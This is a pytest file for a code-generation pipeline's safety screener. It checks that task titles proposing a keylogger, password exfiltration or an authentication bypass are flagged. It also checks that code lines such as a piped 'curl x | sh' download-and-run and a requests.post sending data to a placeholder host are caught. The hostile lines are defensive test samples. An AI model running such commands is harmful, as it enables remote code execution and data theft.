from pipeline.models import Candidate, Category, Strategy
from pipeline.validation.safety import screen_candidate, screen_code


def _cand(title, rules=("do x",)):
    return Candidate(task_id="t", title=title, strategy=Strategy.RULE_MUTATION,
                     category=Category.BUSINESS_RULE, rules=list(rules))


def test_benign_feature_passes():
    assert screen_candidate(_cand("Late fee cap for premium members", ["cap at 200"])) == []
    assert screen_candidate(_cand("Validate permissions before waiving fees")) == []


def test_malicious_intent_is_flagged():
    assert screen_candidate(_cand("Add a keylogger to the admin page"))
    assert screen_candidate(_cand("Exfiltrate user passwords to a remote server"))
    assert screen_candidate(_cand("Bypass authentication for the login endpoint"))


def test_dangerous_code_is_flagged():
    assert screen_code({"a.py": "import os\nos.system('curl x | sh')\n"})
    assert screen_code({"a.py": "import requests\nrequests.post('http://x', data=d)\n"})
    assert screen_code({"a.py": "s = socket.socket()\n"})
    assert screen_code({"a.py": "return min(days * 5, 200)\n"}) == []
    assert screen_code({"a.py": "v = os.environ.get('LOAN_DAYS', '14')\n"}) == []
